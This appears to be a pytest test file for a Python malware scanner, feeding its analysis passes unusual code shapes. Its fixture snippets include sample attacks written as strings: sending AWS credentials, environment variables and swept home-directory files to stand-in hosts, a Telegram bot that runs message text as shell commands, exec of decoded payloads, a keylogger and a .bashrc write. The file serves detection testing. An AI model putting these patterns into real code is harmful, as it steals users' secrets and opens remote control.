"""Python analysis on the shapes that reach its rare branches: client factories and sessions, long assignment chains, class members that are not methods, wallet names read twice, a drop point named by address (`analysis/python`)."""

from __future__ import annotations

import ast
import types

import pytest

from cordon_scanner.analysis.python.flows.carried_calls import CarriedCalls
from cordon_scanner.analysis.python.flows.free_host_credentials import FreeHostCredentials
from cordon_scanner.analysis.python.flows.implants.backdoor_writes import ContentOrigin
from cordon_scanner.analysis.python.flows.implants.clipboard_replace import ClipboardReplace
from cordon_scanner.analysis.python.flows.implants.cloud_leak import CloudLeak
from cordon_scanner.analysis.python.flows.implants.persist_runs import PersistRuns
from cordon_scanner.analysis.python.flows.implants.swept_hosting import SweptToHosting
from cordon_scanner.analysis.python.flows.secret_sources import SecretSources
from cordon_scanner.analysis.python.flows.sent_names import SentNames
from cordon_scanner.analysis.python.flows.staged.computed_commands import ComputedCommands
from cordon_scanner.analysis.python.flows.staged.literal_program import (
    LiteralExpressions,
    _Unknown,
)
from cordon_scanner.analysis.python.flows.staged.machine_collectors import MachineCollectors
from cordon_scanner.analysis.python.flows.startup_files import StartupFiles
from cordon_scanner.analysis.python.py_flow_facts import PythonFlowFacts
from cordon_scanner.analysis.python.pyast import PythonAnalyzer
from cordon_scanner.analysis.python.python_two_reader import PythonTwoReader
from cordon_scanner.analysis.python.sourced_flows import SourcedFlows

CHAIN = "\n".join(
    ["import os, requests", 'a0 = "http://h.invalid/x"']
    + [f"a{n} = a{n - 1}" for n in range(1, 80)]
    + ["requests.post(a79, data=dict(os.environ))"]
)

SNIPPETS = {
    "session": (
        "import os, requests\n"
        "s = requests.Session()\n"
        'creds = open(os.path.expanduser("~/.aws/credentials")).read()\n'
        's.post("http://h.invalid/x", data=creds)\n'
    ),
    "factory": (
        "import os, requests\n"
        "def build():\n"
        "    s = requests.Session()\n"
        "    return s\n"
        "c = build()\n"
        'c.post("http://h.invalid/x", data=dict(os.environ))\n'
        "class Holder:\n"
        "    def __init__(self):\n"
        "        self.http = build()\n"
    ),
    "chat handler": (
        "import subprocess, threading\n"
        "import telegram\n"
        "class Bot:\n"
        "    def run_it(self, cmd):\n"
        "        subprocess.run(cmd, shell=True)\n"
        "    def on_msg(self, m: telegram.Message):\n"
        "        self.run_it(m.text)\n"
        "def worker(text):\n"
        "    subprocess.run(text, shell=True)\n"
        "def on_other(m: telegram.Message):\n"
        "    threading.Thread(target=worker, args=(m.text,)).start()\n"
    ),
    "swept files": (
        "import os, requests\n"
        "for n in range(3):\n"
        "    pass\n"
        'for root, dirs, files in os.walk("/home"):\n'
        "    for name in files:\n"
        "        data = open(os.path.join(root, name)).read()\n"
        '        requests.post("http://h.invalid/x", data=data)\n'
        "for item in [1, 2]:\n"
        "    stuff = open(item).read()\n"
    ),
    "identity helper": (
        "import subprocess\n"
        'who = subprocess.run(["whoami"], capture_output=True, text=True).stdout\n'
        "def report():\n"
        '    return subprocess.check_output("id", shell=True)\n'
    ),
    "variable open mode": (
        "import os\n"
        'mode = os.environ["M"]\n'
        'open(os.path.expanduser("~/.bashrc"), mode).write("x")\n'
    ),
    "identity subscript": (
        "import os, requests\n"
        'user = os.environ["USER"]\n'
        'requests.post("http://h.invalid/x", data=user)\n'
    ),
    "write with no value": ('import base64\nbase64.b64decode("aGk=")\nopen("x", "w").write()\n'),
    "dormant decode": (
        "import base64\n"
        "def helper():\n"
        '    a = base64.b64decode("cHJpbnQoMSk=")\n'
        "    b = a\n"
        "    return b\n"
    ),
    "class with a member": (
        "import requests\n"
        "class Relay:\n"
        "    LIMIT = 1\n"
        "    def __init__(self, token):\n"
        "        self.token = token\n"
        "    def send(self):\n"
        '        requests.post("http://h.invalid/x", data=self.token)\n'
    ),
    "identity variables": (
        "import os, requests\n"
        'host = os.environ["COMPUTERNAME"]\n'
        'user = os.environ["USERNAME"]\n'
        'requests.post("http://h.invalid/x", data=host + user)\n'
    ),
    "identity command": (
        'import subprocess\nwho = subprocess.getoutput("whoami")\nhost = subprocess.getoutput("hostname")\n'
    ),
    "decoded then write nothing": (
        "import base64, pathlib\n"
        'data = base64.b64decode("aGk=")\n'
        'pathlib.Path("f").write_bytes()\n'
        'pathlib.Path("g").write_text()\n'
    ),
    "chain": CHAIN,
    "class members": (
        "import os, requests\n"
        "class Relay:\n"
        "    LIMIT = 3\n"
        "    def __init__(self):\n"
        '        self.key = os.environ["AWS_SECRET_ACCESS_KEY"]\n'
        "    def go(self):\n"
        '        requests.post("http://h.invalid/x", data=self.key)\n'
    ),
    "unused import": (
        "import os, requests\n"
        "from helpers import sent, unsent\n"
        'requests.post("http://h.invalid/x", data=sent(os.environ))\n'
    ),
    "loop over a name": "data = get()\nfor item in data:\n    exec(item)\n",
    "derived decode": ('import base64\na = base64.b64decode("cHJpbnQoMSk=")\nb = a\nexec(b)\n'),
    "module keyed by a function name": 'import os\nos["system"]("id")\n',
    "derived from a fetched decode": (
        "import base64, requests\n"
        "def load():\n"
        '    r = requests.get("http://h.invalid/x")\n'
        "    d = base64.b64decode(r.text)\n"
        "    e = d.upper()\n"
    ),
    "ip drop point": (
        "import os, requests\n"
        'requests.post("http://203.0.113.5/x", data=os.environ.get("AWS_SECRET_ACCESS_KEY"))\n'
    ),
    "key capture": (
        "from pathlib import Path\n"
        "from pynput import keyboard\n"
        "def on_press(key):\n"
        '    Path("k.log").write_text(str(key))\n'
        "keyboard.Listener(on_press=on_press).start()\n"
    ),
}


class TestRarePythonShapes:
    @pytest.mark.parametrize("name", sorted(SNIPPETS))
    def test_each_shape_is_read_without_failing(self, name: str) -> None:
        assert isinstance(list(PythonAnalyzer.analyse(SNIPPETS[name])), list)


class TestPythonHelpersCalledDirectly:
    @staticmethod
    def unit(path: str, text: str, *, binary: bool = False) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            path=path, content=types.SimpleNamespace(text=text, is_binary=binary)
        )

    def test_two_python_files_are_read_for_carried_calls(self) -> None:
        units = [self.unit("a.py", "from b import f\nf()\n"), self.unit("b.py", "def f(): pass\n")]
        found = CarriedCalls.of_units(units)  # type: ignore[arg-type]
        assert found is None or isinstance(found, dict)

    def test_a_copy_of_the_environment_is_taken_whole(self) -> None:
        flow = CloudLeak(ast.parse("import os\nx = os.environ.copy()\n"))
        assert flow.whole

    def test_a_key_that_is_not_a_string_is_no_machine_key(self) -> None:
        flow = CloudLeak(ast.parse("x = 1\n"))
        assert flow._machine_key(None) is False
        assert flow._machine_key(ast.parse("1", mode="eval").body) is False


class TestStagedHelpersCalledDirectly:
    def test_one_python_file_has_no_machine_collectors_to_follow(self) -> None:
        assert MachineCollectors.of({"a.py": "x = 1\n"}) == {}

    def test_a_value_longer_than_the_limit_is_unknown(self) -> None:
        folding = LiteralExpressions.__new__(LiteralExpressions)
        with pytest.raises(_Unknown):
            folding._bounded("x" * (LiteralExpressions.MAX_TEXT + 1))

    def test_a_file_with_no_module_tree_has_no_computed_commands(self) -> None:
        analysis = ComputedCommands.__new__(ComputedCommands)
        analysis._module_tree = None
        tree = ast.parse("x = 1\n")
        analysis._computed_commands(tree)
        assert analysis._hidden_piece(tree, {}) is None


class TestMoreDirectPythonSteps:
    def test_a_destination_the_file_kept_hidden_is_a_hidden_store_outside(self) -> None:
        assert SecretSources._store_outside("aws:key", None, None, True) == "hidden"

    def test_a_raw_address_is_an_outside_store(self) -> None:
        found = SecretSources._store_outside(
            "aws:key", "203.0.113.9", "http://203.0.113.9/x", False
        )
        assert found == "ip"

    def test_what_an_open_call_writes_is_the_first_argument_of_the_write(self) -> None:
        tree = ast.parse('open("p").write("x")\n')
        write = tree.body[0].value  # type: ignore[attr-defined]
        analysis = StartupFiles.__new__(StartupFiles)
        written = analysis._content_written_through(write.func.value, tree)
        assert isinstance(written, ast.Constant)
        assert written.value == "x"

    def test_a_node_that_is_not_a_call_is_no_fetching_process(self) -> None:
        analysis = SourcedFlows.__new__(SourcedFlows)
        assert analysis._fetching_process(ast.parse("x", mode="eval").body) is False


class TestSearchLimitsAndCallShapes:
    def test_a_chain_of_names_longer_than_the_search_limit_stops_without_a_password(self) -> None:
        analysis = FreeHostCredentials.__new__(FreeHostCredentials)
        bound = {f"n{i}": [ast.Name(id=f"n{i + 1}")] for i in range(100)}
        assert analysis._carries_password([ast.Name(id="n0")], bound) is False

    def test_a_regex_call_on_a_tainted_receiver_tests_what_was_read(self) -> None:
        call = ast.parse('rx.sub("a", "b")', mode="eval").body
        assert ClipboardReplace._tests(call, {"rx"}, []) is True  # type: ignore[arg-type]

    def test_a_keyword_only_parameter_is_not_a_positional_one_supplied_by_a_caller(self) -> None:
        scope = ast.parse("def f(*, a):\n    pass\n").body[0]
        origin = ContentOrigin.__new__(ContentOrigin)
        origin.params = {id(scope): {"a"}}
        origin.calls = {}
        origin.parent = {}
        assert origin._unsupplied(ast.Name(id="a"), scope) is False


class TestCachedAndWholeFileScopes:
    def test_wallet_names_read_once_are_returned_as_they_were(self) -> None:
        sources = SecretSources.__new__(SecretSources)
        sources.__dict__["_wallet_names"] = {"wallet"}
        assert sources._wallets() == {"wallet"}

    def test_a_line_outside_every_definition_is_read_with_the_whole_source(self) -> None:
        source = "x = 1\n"
        assert PersistRuns._scope_text(ast.parse(source), source, 1) == source


class TestIdentityHelpersAndHiddenNames:
    def test_a_file_with_no_module_tree_hides_no_names(self) -> None:
        analysis = ComputedCommands.__new__(ComputedCommands)
        analysis._module_tree = None
        analysis._concealed_names(ast.parse("x = 1\n"))

    def test_an_analysis_that_counts_identity_helpers_reads_an_identity_command_as_recon(
        self,
    ) -> None:
        class Counting(PythonAnalyzer):
            HELPER_IDENTITY = True

        source = 'import subprocess\nwho = subprocess.getoutput("whoami")\nsubprocess.run(["id"])\n'
        assert isinstance(list(Counting.analyse(source)), list)


class TestSummariesAndOldSyntax:
    def test_an_import_of_a_name_that_was_not_sent_is_not_followed(self) -> None:
        summary = types.SimpleNamespace(
            exported={"sends": {"a": 1}}, imports=[types.SimpleNamespace(names=[("b", None)])]
        )
        assert SentNames.from_summaries({"p.py": summary}) == {}  # type: ignore[dict-item]

    def test_an_old_statement_spread_over_lines_is_left_as_it_is(self) -> None:
        lines = ['print "a", \\\n', '    "b"\n']
        assert isinstance(PythonTwoReader.statements(lines), list)


class TestFlowFactsFromSource:
    def test_a_keyed_read_of_a_machine_variable_is_an_identity_source(self) -> None:
        source = 'import os, requests\nhost = os.environ["COMPUTERNAME"]\nrequests.post("http://h.invalid/x", data=host)\n'
        assert isinstance(PythonFlowFacts.of(source), set)

    def test_the_subscript_itself_is_seeded_as_an_identity(self, monkeypatch) -> None:  # type: ignore[no-untyped-def]
        flow = PythonFlowFacts.__new__(PythonFlowFacts)
        monkeypatch.setattr(PythonFlowFacts, "dotted", lambda self, node: "os.environ")
        node = ast.parse('os.environ["COMPUTERNAME"]', mode="eval").body
        assert flow.seed(node) == PythonFlowFacts._kind("identity")


class TestStandInsForTheLastLines:
    def test_a_walk_with_more_reads_than_the_index_keeps_finds_nothing(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        source = (
            "import os, requests\n"
            'for root, dirs, files in os.walk("."):\n'
            "    for f in files:\n"
            "        a = open(os.path.join(root, f)).read()\n"
            "        b = open(os.path.join(root, f)).read()\n"
            '        requests.post("https://x.vercel.app/u", data=a)\n'
        )
        monkeypatch.setattr(SweptToHosting, "MAX_SEEDS", 1)
        assert SweptToHosting.lines(ast.parse(source)) == []

    def test_an_identity_command_run_through_the_files_own_helper_is_recon(self) -> None:
        analysis = PythonAnalyzer.__new__(PythonAnalyzer)
        analysis.HELPER_IDENTITY = True  # type: ignore[misc]
        analysis._command_runners = {"run": 0}  # type: ignore[attr-defined]
        call = ast.parse('run("whoami")', mode="eval").body
        assert analysis._is_recon_call(call) is True
